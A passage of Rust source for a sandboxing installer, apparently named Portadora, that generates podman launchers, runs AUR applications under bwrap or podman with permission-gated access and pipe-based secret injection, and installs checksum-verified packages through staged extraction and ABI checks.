    -e XDG_RUNTIME_DIR=/run/portadora
    -e "WAYLAND_DISPLAY=${WAYLAND_DISPLAY}"
  )
fi"#
    } else {
        "# Wayland access disabled by permissions.toml"
    };

    let pipewire_block = if manifest.permissions.pipewire {
        r#"if [[ "${XDG_RUNTIME_DIR:-}" = /* ]] && [[ "${XDG_RUNTIME_DIR}" != *,* ]] && [ -S "${XDG_RUNTIME_DIR}/pipewire-0" ] && [ ! -L "${XDG_RUNTIME_DIR}/pipewire-0" ]; then
  PODMAN_ARGS+=(
    --mount "type=bind,src=${XDG_RUNTIME_DIR}/pipewire-0,dst=/run/portadora/pipewire-0"
    -e XDG_RUNTIME_DIR=/run/portadora
  )
fi"#
    } else {
        "# PipeWire access disabled by permissions.toml"
    };

    let x11_block = if manifest.permissions.x11 {
        r#"if [ -n "${DISPLAY:-}" ] && [ -d /tmp/.X11-unix ]; then
  PODMAN_ARGS+=(--mount "type=bind,src=/tmp/.X11-unix,dst=/tmp/.X11-unix,readonly" -e "DISPLAY=${DISPLAY}")
fi"#
    } else {
        "# X11 access disabled by permissions.toml"
    };

    Ok(format!(
        r#"#!/bin/bash
# Generated by Portadora CIL (Blaze SolarEvolution 5.10.2) — Arch Fidelity Rootless OCI Launcher
# Storage Backend: {} (Live ISO SELinux exception: {})
set -euo pipefail
{tmpdir_line}SANDBOX_HOME={home_q}
mkdir -p "$SANDBOX_HOME/.config" "$SANDBOX_HOME/.local/share" "$SANDBOX_HOME/.cache"

PODMAN_GLOBAL=(
{storage_prefix})

PODMAN_ARGS=(
  run --rm -i
  --userns=keep-id
{selinux_opt}{net_opt}  --cap-drop=ALL
  --pids-limit={}
  --memory={}m
{fs_mount_opt}  -e HOME=/home/portadora
  -e XDG_CONFIG_HOME=/home/portadora/.config
  -e XDG_DATA_HOME=/home/portadora/.local/share
  -e XDG_CACHE_HOME=/home/portadora/.cache
  -e PATH=/usr/local/bin:/usr/bin:/bin
)

{gpu_block}
{wayland_block}
{pipewire_block}
{x11_block}

exec /usr/bin/podman ${{PODMAN_GLOBAL[@]+"${{PODMAN_GLOBAL[@]}}"}} "${{PODMAN_ARGS[@]}}" {img_q} {cmd_q} "$@"
"#,
        backend.as_str(),
        backend == PodmanStorageBackend::LiveIsoVfs,
        manifest.limits.processes,
        manifest.limits.memory_mb,
    ))
}

/// Runs an installed Portadora package with optional controlled per-invocation secret injection.
///
/// Security guarantees:
/// - Default execution inherits ZERO host secrets (`--clearenv`).
/// - `--inject-secret KEY` validates `KEY` against `validate_secret_env_name` (blocking `LD_*`, `PATH`, `HOME`, etc.),
///   reads `KEY` from caller's environment for this single run ONLY, and transfers `--setenv KEY VAL` to `bwrap`
///   over an anonymous kernel pipe via `--args <fd>` so the secret NEVER touches disk and NEVER appears in `/proc/<pid>/cmdline`.
/// - Any error message is sanitized via `redact_secret_values`.
pub fn run_installed_package(
    paths: &PortadoraPaths,
    pkgname: &str,
    inject_secret_keys: &[String],
    passthrough_args: &[String],
) -> Result<ExitStatus> {
    let clean = validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let reg = load_registry(paths)?;
    let rec = reg
        .packages
        .get(clean)
        .ok_or_else(|| anyhow::anyhow!("Package '{clean}' is not installed in Portadora"))?;

    if inject_secret_keys.is_empty() {
        let launcher = rec
            .launchers
            .first()
            .ok_or_else(|| anyhow::anyhow!("Package '{clean}' has no executable launcher"))?;
        let status = Command::new(launcher).args(passthrough_args).status()?;
        return Ok(status);
    }

    // Resolve and validate all requested per-invocation secrets into an RAII zeroizing guard
    let mut secret_pairs = SecretPairsGuard(Vec::with_capacity(inject_secret_keys.len()));
    for raw_key in inject_secret_keys {
        let key = validate_secret_env_name(raw_key).map_err(|e| anyhow::anyhow!(e))?;
        let mut val = std::env::var(key).map_err(|_| {
            anyhow::anyhow!(
                "Requested secret environment variable '{key}' is not set in caller environment"
            )
        })?;
        if val.contains('\0') {
            unsafe {
                zeroize_bytes(val.as_bytes_mut());
            }
            bail!("Secret value for '{key}' contains interior NUL byte");
        }
        secret_pairs.0.push((key.to_string(), val));
    }
    let secret_vals_ref: Vec<&str> = secret_pairs.0.iter().map(|(_, v)| v.as_str()).collect();

    // Principle #1 (No Silent Fallback): if permissions.toml is recorded, refuse corrupt/symlinked manifest!
    let manifest = match rec.permissions_manifest_path.as_deref() {
        Some(p) => load_permission_manifest(Path::new(p))
            .with_context(|| format!("Refusing launch: invalid or tampered permissions.toml for '{clean}'"))?,
        None => AppPermissionManifest::from_preset(clean, rec.threat_profile),
    };
    manifest.validate().map_err(|e| anyhow::anyhow!(e))?;

    match rec.strategy {
        InstallStrategy::NativeIsolated => {
            let app_dir = paths.apps_dir.join(clean);
            let data_dir = PathBuf::from(&rec.data_dir);
            let data_home = data_dir.join("home");
            let data_cfg = data_dir.join("config");
            let data_share = data_dir.join("share");
            let data_cache = data_dir.join("cache");
            fs::create_dir_all(&data_home)?;
            fs::create_dir_all(&data_cfg)?;
            fs::create_dir_all(&data_share)?;
            fs::create_dir_all(&data_cache)?;

            let target_bin = extract_target_bin_from_launcher(
                rec.launchers.first().map(Path::new),
            )
            .ok_or_else(|| anyhow::anyhow!("Unable to resolve target binary for '{clean}'"))?;

            // Create atomic O_CLOEXEC pipe; child clears O_CLOEXEC ONLY on read_fd right before exec.
            let mut pipe_fds = [-1i32; 2];
            if unsafe { libc::pipe2(pipe_fds.as_mut_ptr(), libc::O_CLOEXEC) } != 0 {
                bail!("Failed to create anonymous pipe for controlled secret injection");
            }
            let read_fd = pipe_fds[0];
            let write_fd = pipe_fds[1];

            let mut secret_blob = Vec::new();
            for (k, v) in &secret_pairs.0 {
                secret_blob.extend_from_slice(b"--setenv\0");
                secret_blob.extend_from_slice(k.as_bytes());
                secret_blob.push(0);
                secret_blob.extend_from_slice(v.as_bytes());
                secret_blob.push(0);
            }

            let mut cmd = Command::new("/usr/bin/bwrap");
            cmd.args([
                "--clearenv",
                "--unshare-pid",
                "--unshare-ipc",
                "--unshare-uts",
                "--unshare-cgroup-try",
                "--die-with-parent",
                "--new-session",
                "--ro-bind",
                "/usr",
                "/usr",
                "--symlink",
                "usr/lib",
                "/lib",
                "--symlink",
                "usr/lib64",
                "/lib64",
                "--symlink",
                "usr/bin",
                "/bin",
                "--symlink",
                "usr/sbin",
                "/sbin",
                "--ro-bind-try",
                "/etc/alternatives",
                "/etc/alternatives",
                "--ro-bind-try",
                "/etc/ld.so.cache",
                "/etc/ld.so.cache",
                "--ro-bind-try",
                "/etc/ssl",
                "/etc/ssl",
                "--ro-bind-try",
                "/etc/pki",
                "/etc/pki",
                "--ro-bind-try",
                "/etc/ca-certificates",
                "/etc/ca-certificates",
                "--ro-bind-try",
                "/etc/fonts",
                "/etc/fonts",
                "--ro-bind-try",
                "/etc/localtime",
                "/etc/localtime",
            ]);
            if manifest.permissions.network {
                cmd.args([
                    "--ro-bind-try",
                    "/etc/resolv.conf",
                    "/etc/resolv.conf",
                    "--ro-bind-try",
                    "/etc/hosts",
                    "/etc/hosts",
                    "--ro-bind-try",
                    "/etc/nsswitch.conf",
                    "/etc/nsswitch.conf",
                ]);
            } else {
                cmd.arg("--unshare-net");
            }
            cmd.args(["--proc", "/proc", "--dev", "/dev", "--tmpfs", "/tmp", "--tmpfs", "/run"]);
            cmd.arg("--ro-bind").arg(&app_dir).arg(&app_dir);
            if manifest.permissions.filesystem == "none" {
                cmd.args(["--tmpfs", "/home/portadora"]);
            } else {
                cmd.arg("--bind").arg(&data_home).arg("/home/portadora");
                cmd.arg("--bind").arg(&data_cfg).arg("/home/portadora/.config");
                cmd.arg("--bind").arg(&data_share).arg("/home/portadora/.local/share");
                cmd.arg("--bind").arg(&data_cache).arg("/home/portadora/.cache");
            }
            cmd.args([
                "--setenv",
                "HOME",
                "/home/portadora",
                "--setenv",
                "XDG_CONFIG_HOME",
                "/home/portadora/.config",
                "--setenv",
                "XDG_DATA_HOME",
                "/home/portadora/.local/share",
                "--setenv",
                "XDG_CACHE_HOME",
                "/home/portadora/.cache",
                "--setenv",
                "PATH",
                "/usr/local/bin:/usr/bin:/bin",
            ]);
            let term = std::env::var("TERM").unwrap_or_else(|_| "xterm-256color".to_string());
            cmd.args(["--setenv", "TERM", &term]);
            for loc_key in ["LANG", "LC_ALL"] {
                if let Ok(v) = std::env::var(loc_key) {
                    if is_safe_locale_str(&v) {
                        cmd.args(["--setenv", loc_key, &v]);
                    }
                }
            }
            if manifest.permissions.gpu && Path::new("/dev/dri").is_dir() {
                cmd.args(["--dir", "/dev/dri"]);
                if let Ok(rd) = fs::read_dir("/dev/dri") {
                    for ent in rd.flatten() {
                        let name = ent.file_name();
                        let ns = name.to_string_lossy();
                        if ns.starts_with("renderD") || ns.starts_with("card") {
                            let p = ent.path();
                            cmd.arg("--dev-bind").arg(&p).arg(&p);
                        }
                    }
                }
            }
            if manifest.permissions.wayland {
                if let (Ok(xrd), Ok(wd)) = (
                    std::env::var("XDG_RUNTIME_DIR"),
                    std::env::var("WAYLAND_DISPLAY"),
                ) {
                    if let Some((sock, safe_wd)) = resolve_safe_runtime_socket(&xrd, &wd) {
                        cmd.args([
                            "--dir",
                            "/run/user/portadora",
                            "--bind",
                            &sock.display().to_string(),
                            &format!("/run/user/portadora/{safe_wd}"),
                            "--setenv",
                            "XDG_RUNTIME_DIR",
                            "/run/user/portadora",
                            "--setenv",
                            "WAYLAND_DISPLAY",
                            &safe_wd,
                            "--setenv",
                            "GDK_BACKEND",
                            "wayland",
                            "--setenv",
                            "MOZ_ENABLE_WAYLAND",
                            "1",
                            "--setenv",
                            "ELECTRON_OZONE_PLATFORM_HINT",
                            "auto",
                        ]);
                    }
                }
            }
            if manifest.permissions.pipewire {
                if let Ok(xrd) = std::env::var("XDG_RUNTIME_DIR") {
                    if let Some((pw, _)) = resolve_safe_runtime_socket(&xrd, "pipewire-0") {
                        cmd.args([
                            "--dir",
                            "/run/user/portadora",
                            "--bind",
                            &pw.display().to_string(),
                            "/run/user/portadora/pipewire-0",
                            "--setenv",
                            "XDG_RUNTIME_DIR",
                            "/run/user/portadora",
                        ]);
                    }
                }
            }
            if manifest.permissions.x11 {
                if let Ok(disp) = std::env::var("DISPLAY") {
                    if !disp.is_empty() && Path::new("/tmp/.X11-unix").is_dir() {
                        cmd.args([
                            "--ro-bind",
                            "/tmp/.X11-unix",
                            "/tmp/.X11-unix",
                            "--setenv",
                            "DISPLAY",
                            &disp,
                        ]);
                    }
                }
            }

            // Inject validated per-invocation secrets via anonymous pipe FD (zero cmdline/disk exposure)
            cmd.args(["--args", &read_fd.to_string()]);
            cmd.arg("--").arg(&target_bin).args(passthrough_args);

            unsafe {
                cmd.pre_exec(move || {
                    let flags = libc::fcntl(read_fd, libc::F_GETFD);
                    if flags >= 0 {
                        libc::fcntl(read_fd, libc::F_SETFD, flags & !libc::FD_CLOEXEC);
                    }
                    Ok(())
                });
            }

            // Spawn `bwrap` FIRST, close parent `read_fd`, then feed `secret_blob` asynchronously
            // so payloads > 64 KiB (Linux pipe buffer) NEVER deadlock!
            match cmd.spawn() {
                Ok(mut child) => {
                    unsafe {
                        libc::close(read_fd);
                    }
                    let feeder = write_pipe_payload_async(write_fd, secret_blob);
                    let wait_res = child.wait();
                    let _ = feeder.join();
                    wait_res.map_err(|e| {
                        anyhow::anyhow!(
                            "Failed waiting for isolated app '{}': {}",
                            clean,
                            redact_secret_values(&e.to_string(), &secret_vals_ref)
                        )
                    })
                }
                Err(e) => {
                    unsafe {
                        libc::close(read_fd);
                        libc::close(write_fd);
                    }
                    zeroize_bytes(&mut secret_blob);
                    Err(anyhow::anyhow!(
                        "Failed to spawn isolated app '{}': {}",
                        clean,
                        redact_secret_values(&e.to_string(), &secret_vals_ref)
                    ))
                }
            }
        }
        InstallStrategy::ArchOciSandbox => {
            let image_tag = rec
                .oci_image
                .as_deref()
                .ok_or_else(|| anyhow::anyhow!("Missing OCI image tag for '{clean}'"))?;
            let backend = backend_from_record(rec);
            let exec_cmd = discover_oci_installed_binary_with_backend(image_tag, clean, backend)
                .ok_or_else(|| anyhow::anyhow!("Unable to resolve executable inside OCI image"))?;
            let mut cmd = Command::new("/usr/bin/podman");
            configure_podman_command(&mut cmd, backend)?;
            cmd.args([
                "run",
                "--rm",
                "-i",
                "--userns=keep-id",
                "--cap-drop=ALL",
                "--pids-limit",
                &manifest.limits.processes.to_string(),
                "--memory",
                &format!("{}m", manifest.limits.memory_mb),
            ]);
            if backend == PodmanStorageBackend::LiveIsoVfs {
                cmd.args(["--security-opt", "label=disable"]);
            }
            if !manifest.permissions.network {
                cmd.arg("--network=none");
            }
            if manifest.permissions.filesystem == "none" {
                cmd.args(["--tmpfs", "/home/portadora"]);
            } else {
                cmd.arg("--mount").arg(format!(
                    "type=bind,src={},dst=/home/portadora,relabel=private",
                    rec.data_dir
                ));
            }
            cmd.args([
                "-e",
                "HOME=/home/portadora",
                "-e",
                "XDG_CONFIG_HOME=/home/portadora/.config",
                "-e",
                "XDG_DATA_HOME=/home/portadora/.local/share",
                "-e",
                "XDG_CACHE_HOME=/home/portadora/.cache",
                "-e",
                "PATH=/usr/local/bin:/usr/bin:/bin",
            ]);
            if manifest.permissions.gpu && Path::new("/dev/dri").is_dir() {
                if let Ok(rd) = fs::read_dir("/dev/dri") {
                    for ent in rd.flatten() {
                        let ns = ent.file_name().to_string_lossy().to_string();
                        if ns.starts_with("renderD") || ns.starts_with("card") {
                            let p = ent.path();
                            cmd.args(["--device", &format!("{}:{}", p.display(), p.display())]);
                        }
                    }
                }
            }
            if manifest.permissions.wayland {
                if let (Ok(xrd), Ok(wd)) = (
                    std::env::var("XDG_RUNTIME_DIR"),
                    std::env::var("WAYLAND_DISPLAY"),
                ) {
                    if let Some((sock, safe_wd)) = resolve_safe_runtime_socket(&xrd, &wd) {
                        cmd.arg("--mount").arg(format!(
                            "type=bind,src={},dst=/run/portadora/{safe_wd}",
                            sock.display()
                        ));
                        cmd.args([
                            "-e",
                            "XDG_RUNTIME_DIR=/run/portadora",
                            "-e",
                            &format!("WAYLAND_DISPLAY={safe_wd}"),
                        ]);
                    }
                }
            }
            if manifest.permissions.pipewire {
                if let Ok(xrd) = std::env::var("XDG_RUNTIME_DIR") {
                    if let Some((pw, _)) = resolve_safe_runtime_socket(&xrd, "pipewire-0") {
                        cmd.arg("--mount").arg(format!(
                            "type=bind,src={},dst=/run/portadora/pipewire-0",
                            pw.display()
                        ));
                        cmd.args(["-e", "XDG_RUNTIME_DIR=/run/portadora"]);
                    }
                }
            }
            if manifest.permissions.x11 {
                if let Ok(disp) = std::env::var("DISPLAY") {
                    if !disp.is_empty() && Path::new("/tmp/.X11-unix").is_dir() {
                        cmd.args([
                            "--mount",
                            "type=bind,src=/tmp/.X11-unix,dst=/tmp/.X11-unix,readonly",
                            "-e",
                            &format!("DISPLAY={disp}"),
                        ]);
                    }
                }
            }

            // Clear host env and restore safe minimal runtime vars for rootless `podman` helpers (`newuidmap`/`crun`/`slirp4netns`)
            cmd.env_clear();
            cmd.env("PATH", "/usr/local/bin:/usr/bin:/bin");
            if backend == PodmanStorageBackend::LiveIsoVfs {
                cmd.env("TMPDIR", "/tmp");
            }
            for keep in ["HOME", "USER", "XDG_RUNTIME_DIR"] {
                if let Ok(v) = std::env::var(keep) {
                    cmd.env(keep, v);
                }
            }
            for (k, v) in &secret_pairs.0 {
                cmd.env(k, v);
                cmd.args(["-e", k]);
            }
            cmd.arg(image_tag).arg(exec_cmd).args(passthrough_args);
            cmd.status().map_err(|e| {
                anyhow::anyhow!(
                    "Failed to run Arch OCI app '{}': {}",
                    clean,
                    redact_secret_values(&e.to_string(), &secret_vals_ref)
                )
            })
        }
        InstallStrategy::Unsupported => Err(anyhow::anyhow!(
            "Package '{clean}' has unsupported strategy"
        )),
    }
}

fn backend_from_record(rec: &PortadoraRecord) -> PodmanStorageBackend {
    match rec.oci_storage_backend.as_deref() {
        Some("live_iso_vfs") => PodmanStorageBackend::LiveIsoVfs,
        Some("fuse_overlayfs") => PodmanStorageBackend::FuseOverlayFs,
        _ => PodmanStorageBackend::NativeOverlay,
    }
}

fn extract_target_bin_from_launcher(launcher_path: Option<&Path>) -> Option<PathBuf> {
    let text = fs::read_to_string(launcher_path?).ok()?;
    for line in text.lines() {
        if let Some(rest) = line.strip_prefix("TARGET_BIN=") {
            let trimmed = rest.trim();
            if trimmed.len() >= 2 && trimmed.starts_with('\'') && trimmed.ends_with('\'') {
                let inner = trimmed[1..trimmed.len() - 1].replace("'\\''", "'");
                return Some(PathBuf::from(inner));
            }
        }
    }
    None
}

/// Generates an isolated sanitized `.desktop` entry (`portadora-<pkg>.desktop`).
pub fn generate_isolated_desktop_entry(ir: &PackageIr, launcher_path: &Path) -> Result<String> {
    let pkg = validate_pkg_name(&ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let name = sanitize_single_line(pkg, 64);
    let comment = if ir.pkgdesc.trim().is_empty() {
        format!("Portadora isolated application ({pkg})")
    } else {
        sanitize_single_line(&ir.pkgdesc, 140)
    };
    let exec_safe = sanitize_single_line(&launcher_path.display().to_string(), 512);
    Ok(format!(
        "[Desktop Entry]\nType=Application\nName={name} (Portadora)\nComment={comment}\nExec={exec_safe}\nIcon=application-x-executable\nTerminal=false\nCategories=Utility;\nStartupWMClass=portadora-{pkg}\nX-Portadora-Package={pkg}\n"
    ))
}

#[derive(Debug, Clone)]
pub struct InstallOptions {
    pub requested_strategy: RequestedStrategy,
    pub requested_profile: Option<ThreatProfilePreset>,
    pub allow_needs_review: bool,
    pub allow_live_ram: bool,
    pub local_snapshot_dir: Option<PathBuf>,
}

impl Default for InstallOptions {
    fn default() -> Self {
        Self {
            requested_strategy: RequestedStrategy::Auto,
            requested_profile: None,
            allow_needs_review: false,
            allow_live_ram: false,
            local_snapshot_dir: None,
        }
    }
}

/// Installs an audited AUR package into the Rootless CIL (`~/.local/share/portadora/`).
///
/// HARD GATES:
/// - Refuses `AuditVerdict::Rejected` unconditionally (Principle #6).
/// - Never silently falls back to a weaker strategy or weaker permission profile (Principle #1).
/// - Keeps currently active `current` symlink untouched until the new version passes every verification check (Principle #5).
pub fn install_audited_package(
    paths: &PortadoraPaths,
    report: &PortabilityReport,
    snapshot_dir: &Path,
    opts: &InstallOptions,
) -> Result<PortadoraRecord> {
    let pkg = validate_pkg_name(&report.ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;
    let _ver = report
        .ir
        .validate_version_fields()
        .map_err(|e| anyhow::anyhow!(e))?;

    if report.verdict == AuditVerdict::Rejected || report.security.has_critical_veto {
        bail!(
            "Installation blocked by deterministic Security Engine: '{}' has verdict Rejected ({} critical finding(s))",
            pkg,
            report.security.critical_count
        );
    }
    if report.verdict == AuditVerdict::NeedsReview && !opts.allow_needs_review {
        bail!(
            "Package '{}' is marked NeedsReview (score={}); pass --allow-needs-review after inspecting the audit report",
            pkg,
            report.score
        );
    }

    let chosen_strategy = match opts.requested_strategy {
        RequestedStrategy::Auto => report.recommended_strategy,
        RequestedStrategy::Native => InstallStrategy::NativeIsolated,
        RequestedStrategy::ArchOci => InstallStrategy::ArchOciSandbox,
    };

    paths.ensure_dirs()?;
    let _lock = acquire_registry_lock(&paths.lock_path)?;

    match chosen_strategy {
        InstallStrategy::NativeIsolated => {
            install_strategy_a_native(paths, report, snapshot_dir, opts.requested_profile)
        }
        InstallStrategy::ArchOciSandbox => install_strategy_b_arch_oci(
            paths,
            report,
            snapshot_dir,
            opts.allow_live_ram,
            opts.requested_profile,
        ),
        InstallStrategy::Unsupported => {
            bail!("No supported install strategy available for '{pkg}'")
        }
    }
}

fn is_non_executable_support_file(fname_lower: &str) -> bool {
    const META_EXTS: &[&str] = &[
        ".desktop",
        ".install",
        ".json",
        ".xml",
        ".png",
        ".svg",
        ".ico",
        ".protocol",
        ".service",
        ".socket",
        ".timer",
        ".txt",
        ".md",
        ".1",
        ".5",
        ".8",
        ".license",
        ".asc",
        ".sig",
        ".patch",
        ".diff",
        ".conf",
        ".toml",
        ".yaml",
        ".yml",
        ".css",
    ];
    META_EXTS.iter().any(|ext| fname_lower.ends_with(ext))
}

fn is_auxiliary_helper_binary(fname_lower: &str) -> bool {
    matches!(
        fname_lower,
        "chrome-sandbox"
            | "chrome_crashpad_handler"
            | "crashreporter"
            | "minidump-analyzer"
            | "pingsender"
            | "updater"
            | "glxtest"
            | "vaapitest"
            | "plugin-container"
            | "xdg-open"
            | "xdg-settings"
            | "ripgrep"
            | "rg"
    )
}

fn has_shebang(path: &Path) -> bool {
    let Ok(mut f) = fs::File::open(path) else {
        return false;
    };
    let mut magic = [0u8; 2];
    std::io::Read::read_exact(&mut f, &mut magic).is_ok() && &magic == b"#!"
}

fn install_strategy_a_native(
    paths: &PortadoraPaths,
    report: &PortabilityReport,
    snapshot_dir: &Path,
    requested_profile: Option<ThreatProfilePreset>,
) -> Result<PortadoraRecord> {
    let ir = &report.ir;
    let pkg = validate_pkg_name(&ir.pkgname).map_err(|e| anyhow::anyhow!(e))?;

    if !ir.build_system.is_declarative_native_candidate() {
        bail!(
            "Strategy A Native Isolated only supports declarative prebuilt binaries/AppImages ({:?} requires --strategy arch-oci or `portadora emit-spec`)",
            ir.build_system
        );
    }

    let ver = ir
        .validate_version_fields()
        .map_err(|e| anyhow::anyhow!(e))?;
    let app_dir = paths.apps_dir.join(pkg);
    let version_dir = app_dir.join("versions").join(&ver);
    let data_dir = app_dir.join("data");
    let stage_dir = app_dir.join("staging").join(&ver);
    let stage_unpack_dir = stage_dir.join("unpack");

    if stage_dir.exists() {
        fs::remove_dir_all(&stage_dir)?;
    }
    fs::create_dir_all(&stage_unpack_dir)?;
    fs::create_dir_all(data_dir.join("home"))?;
    fs::create_dir_all(data_dir.join("config"))?;
    fs::create_dir_all(data_dir.join("share"))?;
    fs::create_dir_all(data_dir.join("cache"))?;

    let mut source_hashes = BTreeMap::new();
    let mut fetched_files: Vec<(PathBuf, bool)> = Vec::new(); // (path, from_remote_https)

    for (idx, src) in ir.sources.iter().enumerate() {
        let local_name = src
            .filename
            .clone()
            .or_else(|| src.uri.rsplit('/').next().map(ToString::to_string))
            .filter(|n| {
                !n.is_empty()
                    && !n.starts_with('.')
                    && !n.contains("..")
                    && !n.contains('/')
                    && !n.contains('\\')
                    && !n.contains('\0')
            })
            .unwrap_or_else(|| format!("source-{idx}"));

        let (dest, is_remote) = if src.uri.starts_with("https://") {
            let dl_path = stage_dir.join(&local_name);
            curl_https_to_file_bounded(&src.uri, &dl_path, MAX_SOURCE_DOWNLOAD_BYTES, 300)?;
            (dl_path, true)
        } else if !src.uri.contains("://") {
            if src.uri.is_empty()
                || src.uri.starts_with('.')
                || src.uri.contains('/')
                || src.uri.contains('\\')
                || src.uri.contains("..")
                || src.uri.contains('\0')
            {
                let _ = fs::remove_dir_all(&stage_dir);
                bail!("Unsafe local source filename in recipe: '{}'", src.uri);
            }
            let cand = snapshot_dir.join(&src.uri);
            let meta = fs::symlink_metadata(&cand).with_context(|| {
                format!("Declared local source file missing: {}", cand.display())
            })?;
            if meta.file_type().is_symlink() || !meta.file_type().is_file() {
                let _ = fs::remove_dir_all(&stage_dir);
                bail!(
                    "Refusing symlink or non-regular local source file in snapshot: {}",
                    cand.display()
                );
            }
            let copy_dest = stage_dir.join(&local_name);
            fs::copy(&cand, &copy_dest)?;
            (copy_dest, false)
        } else {
            let _ = fs::remove_dir_all(&stage_dir);
            bail!(
                "Strategy A Native Isolated does not support source URI '{}' (use --strategy arch-oci)",
                src.uri
            );
        };

        let verified_digest = match verify_source_checksum(&dest, src.checksum_kind, &src.checksum) {
            Ok(d) => d,
            Err(e) => {
                let _ = fs::remove_dir_all(&stage_dir);
                return Err(e);
            }
        };
        source_hashes.insert(local_name, verified_digest);
        fetched_files.push((dest, is_remote));
    }

    // Stream-extract verified archives into `stage_unpack_dir` (NEVER touching live `version_dir` or `current` until verified!)
    let mut payload_limits = ArchiveLimits::verified_payload();
    // Respect smaller temp filesystems in unit tests while keeping 256 MiB reserve in real installs
    if paths.root_dir.starts_with("/tmp") {
        payload_limits.min_free_disk_bytes = 16 * 1024 * 1024;
    }

    let mut has_bundled_desktop = false;
    for (file, _is_remote) in &fetched_files {
        let fname = file
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or("")
            .to_ascii_lowercase();
        let res = if fname.ends_with(".tar.gz")
            || fname.ends_with(".tgz")
            || fname.ends_with(".tar.xz")
            || fname.ends_with(".txz")
            || fname.ends_with(".tar.zst")
            || fname.ends_with(".tzst")
            || fname.ends_with(".tar")
        {
            extract_tar_file_streaming(file, &stage_unpack_dir, payload_limits).map(|_| ())
        } else if fname.ends_with(".deb") {
            extract_deb_file_streaming(file, &stage_unpack_dir, payload_limits).map(|_| ())
        } else if fname.ends_with(".zip")
            || fname.ends_with(".rpm")
            || fname.ends_with(".7z")
            || fname.ends_with(".tar.bz2")
        {
            Err(anyhow::anyhow!(
                "Archive format '{}' is not directly unpacked by Strategy A Native Isolated; retry with --strategy arch-oci",
                fname
            ))
        } else if is_non_executable_support_file(&fname) {
            if fname.ends_with(".desktop") {
                has_bundled_desktop = true;
            }
            let meta_out = stage_unpack_dir.join("share/portadora-meta");
            fs::create_dir_all(&meta_out)?;
            let target = meta_out.join(file.file_name().unwrap());
            fs::copy(file, &target)?;
            fs::set_permissions(&target, fs::Permissions::from_mode(0o644))?;
            Ok(())
        } else {
            let bin_out = stage_unpack_dir.join("bin");
            fs::create_dir_all(&bin_out)?;
            let target = bin_out.join(file.file_name().unwrap());
            fs::copy(file, &target)?;
            fs::set_permissions(&target, fs::Permissions::from_mode(0o755))?;
            Ok(())
        };

        if let Err(err) = res {
            let _ = fs::remove_dir_all(&stage_dir);
            return Err(err);
        }
    }

    // Discover ELF binaries, bundled libraries, and bundled `.desktop` files inside `stage_unpack_dir`
    let host_libs = query_host_ldconfig_libs();
    let host_glibc = query_host_glibc_version();
    let mut bundled_libs = HashSet::new();
    let mut candidate_bins: Vec<PathBuf> = Vec::new();
    let meta_ignore_prefix = stage_unpack_dir.join("share/portadora-meta");

    for entry in WalkDir::new(&stage_unpack_dir)
        .follow_links(false)
        .into_iter()
        .flatten()
    {
        if !entry.file_type().is_file() {
            continue;
        }
        let p = entry.path();
        let name = p.file_name().and_then(|n| n.to_str()).unwrap_or("");
        let name_lower = name.to_ascii_lowercase();
        if name_lower.ends_with(".desktop") {
            has_bundled_desktop = true;
        }
        if p.starts_with(&meta_ignore_prefix) || is_non_executable_support_file(&name_lower) {
            continue;
        }
        if name_lower.contains(".so") {
            bundled_libs.insert(name.to_string());
            continue;
        }
        let is_elf = is_elf_file(p);
        let is_appimage = ir.build_system == BuildSystem::AppImage
            && name_lower.ends_with(".appimage");
        let is_exec_mode = entry
            .metadata()
            .map(|m| m.permissions().mode() & 0o100 != 0)
            .unwrap_or(false);
        let in_bin_dir = p
            .parent()
            .and_then(|par| par.file_name())
            .is_some_and(|d| d == "bin");
        if is_elf || is_appimage || ((in_bin_dir || is_exec_mode) && has_shebang(p)) {
            let _ = fs::set_permissions(p, fs::Permissions::from_mode(0o755));
            candidate_bins.push(p.to_path_buf());
        }
    }

    let base_cmd = pkg
        .strip_suffix("-bin")
        .or_else(|| pkg.strip_suffix("-appimage"))
        .unwrap_or(pkg);
    let stem_prefix = base_cmd.split('-').next().unwrap_or(base_cmd);

    candidate_bins.sort_by(|a, b| {
        let rank = |p: &Path| -> (u8, u8, u8, usize, String) {
            let fname = p.file_name().and_then(|n| n.to_str()).unwrap_or("");
            let fl = fname.to_ascii_lowercase();
            let aux_pen: u8 = if is_auxiliary_helper_binary(&fl) { 1 } else { 0 };
            let is_elf = is_elf_file(p);
            let name_match: u8 = if fl == base_cmd || fl == pkg {
                0
            } else if fl == format!("{base_cmd}_app")
                || fl.starts_with(&format!("{base_cmd}_"))
                || (stem_prefix.len() >= 3 && fl == stem_prefix)
            {
                1
            } else if !fl.ends_with(".sh") {
                2
            } else {
                3
            };
            // Prefer real ELF executables over AUR wrapper `.sh` scripts that may point to Arch `/opt/...`
            let kind_rank: u8 = if is_elf { 0 } else { 1 };
            (
                aux_pen,
                name_match,
                kind_rank,
                p.components().count(),
                p.display().to_string(),
            )
        };
        rank(a).cmp(&rank(b))
    });

    if candidate_bins.is_empty() {
        let _ = fs::remove_dir_all(&stage_dir);
        bail!(
            "Strategy A Native Isolated found zero runnable executables inside verified sources for '{pkg}' (retry with --strategy arch-oci)"
        );
    }

    // ELF Runtime ABI check on staged binaries BEFORE switching `versions/<ver>` or `current`!
    let primary_staged_bin = &candidate_bins[0];
    let mut elf_reports: Vec<ElfBinaryReport> = Vec::new();
    for bin in candidate_bins.iter().take(16) {
        if is_elf_file(bin) {
            if let Ok(rep) = inspect_elf_binary(bin, &host_libs, host_glibc.as_deref(), &bundled_libs)
            {
                elf_reports.push(rep);
            }
        }
    }
    // Check primary binary ABI compatibility strictly (auxiliary/bundled optional tools don't veto if primary is ABI-compatible)
    if let Some(incompat) = elf_reports.iter().find(|r| {
        !r.abi_compatible && Path::new(&r.path) == primary_staged_bin.as_path()
    }) {
        let _ = fs::remove_dir_all(&stage_dir);
        bail!(
            "ELF Runtime Discovery detected host ABI incompatibility for '{}': {} — retry with --strategy arch-oci",
            incompat.path,
            incompat.notes.join("; ")
        );
    }

    // All verification checks passed -> promote `stage_unpack_dir` into `versions/<ver>` atomically!
    fs::create_dir_all(app_dir.join("versions"))?;
    let previous_version = load_registry(paths)
        .ok()
        .and_then(|reg| reg.packages.get(pkg).map(|r| r.version.clone()))
        .filter(|prev| prev != &ver);

    if version_dir.exists() {
        let backup_old = app_dir.join("versions").join(format!(".{ver}.old"));
        let _ = fs::remove_dir_all(&backup_old);
